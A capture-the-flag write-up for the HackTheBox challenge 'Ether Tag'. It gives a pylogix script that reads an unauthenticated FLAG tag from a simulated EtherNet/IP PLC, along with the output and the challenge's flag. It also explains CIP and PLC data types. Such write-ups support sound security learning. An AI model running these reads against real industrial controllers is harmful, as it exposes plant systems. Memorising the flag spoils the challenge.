# HTB Ether Tag :  Writeup

## Challenge Information
- **Name**: Ether Tag
- **Platform**: HackTheBox
- **Category**: ICS / OT Security
- **Difficulty**: Very Easy
- **Target**: `154.57.164.72:31060` (EtherNet/IP)

## Description
We've discovered an EtherNet/IP controller on the network. Your mission: connect to the device and retrieve the value of the FLAG tag.

## Solution Overview

### The Challenge
This is an ICS/OT challenge :  instead of attacking a web server or computer, we're attacking a simulated programmable logic controller (PLC) that uses the EtherNet/IP protocol.

### Key Insight
The `FLAG` tag is stored as a **SINT array** :  an array of 8-bit integers where each integer is the ASCII value of one character. Once we read the array, we convert integers back to characters using Python's `chr()`.

### Attack Path

#### 1. Identify the Protocol
The target speaks EtherNet/IP (CIP over TCP) on port 31060 (non-standard; default is 44818).

#### 2. Select the Right Tool
Standard tools like `nc`, `telnet`, or `curl` won't work :  they don't implement the CIP protocol. We need a library that speaks EtherNet/IP:
- **`pylogix`** :  Best for Allen-Bradley PLC communication
- `pycomm3` :  Alternative EtherNet/IP library

#### 3. Read the FLAG Tag
```python
from pylogix import PLC

comm = PLC()
comm.IPAddress = '154.57.164.72'
comm.Port = 31060

result = comm.Read('FLAG', 50)  # Read 50 elements of the SINT array
```

The initial read without a count returns only the first element:
```python
result = comm.Read('FLAG')  # Returns: 72 ('H')
```

This is because the PLC returns a single integer by default. We need to specify the array length (50 elements) to get the full flag.

#### 4. Decode the Array
```python
data = list(result.Value)  # [72, 84, 66, 123, 51, 116, 104, 51, 114, 110, 51, 116, 49, 112, 95, 112, 119, 110, 51, 100, 125, 0, ...]

# Convert ASCII integers to characters, skipping nulls
flag = ''.join([chr(byte) for byte in data if byte != 0])
# Output: HTB{3th3rn3t1p_pwn3d}
```

### Full Exploit
```python
from pylogix import PLC

host = '154.57.164.72'
port = 31060

comm = PLC()
comm.IPAddress = host
comm.Port = port

print('[*] Connecting to PLC...')
result = comm.Read('FLAG', 50)

if result.Status == 'Success':
    data = list(result.Value)
    print(f'[+] Raw SINT array: {data}')
    flag = ''.join([chr(byte) for byte in data if byte != 0])
    print(f'[+] Decoded flag: {flag}')
else:
    print(f'[-] Read failed: {result.Status}')
```

### Output
```
[*] Connecting to PLC...
[+] Raw SINT array: [72, 84, 66, 123, 51, 116, 104, 51, 114, 110, 51, 116, 49, 112, 95, 112, 119, 110, 51, 100, 125, 0, 0, ...]
[+] Decoded flag: HTB{3th3rn3t1p_pwn3d}
```

## Flag
`HTB{3th3rn3t1p_pwn3d}`

## Conceptual Deep Dive

### What is EtherNet/IP?
EtherNet/IP (Ethernet Industrial Protocol) is an industrial automation protocol developed by Rockwell Automation and standardized by ODVA. Despite the name, "IP" stands for **Industrial Protocol**, not Internet Protocol.

- Runs over standard TCP/IP infrastructure
- Port 44818 for Explicit Messaging (request/response)
- Port 2222 for Implicit/I/O Messaging (real-time streaming)
- CIP (Common Industrial Protocol) is the application layer that carries the actual data

### CIP Object Model
CIP uses an object-oriented model where every device component is represented as an object with attributes:

| Object | Description |
|--------|-------------|
| Identity Object | Device information (name, version, etc.) |
| CIP Object | Common protocol definitions |
| Tag Object | Named variables (the FLAG tag here) |

### PLC Data Types
- **BOOL** :  1 bit (0/1)
- **SINT** :  8 bits (-128 to 127) ← FLAG uses this
- **INT** :  16 bits (-32,768 to 32,767)
- **DINT** :  32 bits (-2,147,483,648 to 2,147,483,647)
- **REAL** :  32-bit IEEE 754 float

### Why SINT Arrays for Strings?
PLCs don't have native string types. The common pattern is to store text as an array of SINT or INT elements, where each element is the ASCII value of one character. This is exactly how the FLAG tag is stored.

```
FLAG : SINT[50]  →  [72, 84, 66, 123, 51, 116, 104, 51, 114, 110, 51, 116, 49, 112, 95, 112, 119, 110, 51, 100, 125, 0, 0, ...]
```

### pylogix API
`pylogix` abstracts the CIP/EtherNet/IP protocol and exposes a clean Python API:
```python
comm.Read(tag_name, count)  # Read tag with specified element count
comm.Read(tag_name)          # Read single element (default count=1)
```

## Common Pitfalls

| Pitfall | Solution |
|---------|----------|
| Read returns only one value | Always specify count: `Read('FLAG', 50)` |
| AttributeError: value | Use `result.Value` (capital V) with pylogix |
| Wrong port | This challenge uses 31060, not default 44818 |
| Standard tools don't work | Need pylogix/pycomm3 :  nc/telnet can't speak CIP |
| Array has trailing nulls | Skip `0` bytes when decoding |

## Key Takeaways
1. ICS devices are often unauthenticated and network-accessible
2. Named tags are self-documenting :  enumerate to understand the system
3. PLCs store strings as integer arrays of ASCII values
4. Always specify array counts when reading from PLCs
5. EtherNet/IP and CIP are distinct but related (EtherNet/IP = TCP/IP envelope, CIP = payload)

## Flag
`HTB{3th3rn3t1p_pwn3d}`
